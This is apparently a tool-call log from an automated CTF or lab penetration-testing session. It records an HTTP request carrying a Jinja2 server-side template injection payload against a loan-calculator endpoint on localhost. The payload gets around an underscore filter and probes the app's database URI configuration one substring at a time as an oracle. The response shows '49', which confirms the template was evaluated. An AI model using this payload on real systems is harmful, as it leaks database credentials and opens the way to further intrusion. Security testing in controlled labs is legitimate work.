# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-19
- **Identifier**: uri_value_multisubstr_oracle
- **Call ID**: 3JDYARPTRjoqyib9WwG8VSj6XCT

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
keyword: loan_principal
method: GET
query-params: principal={%set u='%c'%95%}{%set val='%(' ~ 'SQLALCHEMY' ~ u ~ 'DATABASE' ~ u ~ 'URI)s' % config%}{%if 'mysql' in (val ~ '')%}{%print(1)%}{%endif%}{%if 'test' in (val ~ '')%}{%print(2)%}{%endif%}{%if 'host' in (val ~ '')%}{%print(3)%}{%endif%}{%if 'admin' in (val ~ '')%}{%print(4)%}{%endif%}{%if 'db' in (val ~ '')%}{%print(5)%}{%endif%}{%if 'user' in (val ~ '')%}{%print(6)%}{%endif%}{%if 'DASCTF' in (val ~ '')%}{%print(7)%}{%endif%}{%if 'ctf' in (val ~ '')%}{%print(8)%}{%endif%}{%print(7*7)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (1167 bytes):
GET /total_loan_payments?principal=%7B%25set+u%3D%27%25c%27%2595%25%7D%7B%25set+val%3D%27%25%28%27+~+%27SQLALCHEMY%27+~+u+~+%27DATABASE%27+~+u+~+%27URI%29s%27+%25+config%25%7D%7B%25if+%27mysql%27+in+%28val+~+%27%27%29%25%7D%7B%25print%281%29%25%7D%7B%25endif%25%7D%7B%25if+%27test%27+in+%28val+~+%27%27%29%25%7D%7B%25print%282%29%25%7D%7B%25endif%25%7D%7B%25if+%27host%27+in+%28val+~+%27%27%29%25%7D%7B%25print%283%29%25%7D%7B%25endif%25%7D%7B%25if+%27admin%27+in+%28val+~+%27%27%29%25%7D%7B%25print%284%29%25%7D%7B%25endif%25%7D%7B%25if+%27db%27+in+%28val+~+%27%27%29%25%7D%7B%25print%285%29%25%7D%7B%25endif%25%7D%7B%25if+%27user%27+in+%28val+~+%27%27%29%25%7D%7B%25print%286%29%25%7D%7B%25endif%25%7D%7B%25if+%27DASCTF%27+in+%28val+~+%27%27%29%25%7D%7B%25print%287%29%25%7D%7B%25endif%25%7D%7B%25if+%27ctf%27+in+%28val+~+%27%27%29%25%7D%7B%25print%288%29%25%7D%7B%25endif%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 185ns, connect: 304.66µs, server: 17.151667ms, total: 18.247627ms
[info] response: HTTP/1.1 200 OK (body size: 133)
[info] response packet [size:376] saved to /home/djx/yakit-projects/temp/http-response-3148815038.txt
[info] response packet (376 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 07:09:21 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 133


        { "loan_principal": "49" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
        
[info] searching keyword pattern: loan_principal
[info] keyword match:
   9 | Content-Length: 133
  10 | 
  11 | 
  12 >         { "loan_principal": "49" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
                   ^~~~~~~~~~~~~~~                                                                                                
  13 |         

``````````

## STDERR

(empty)
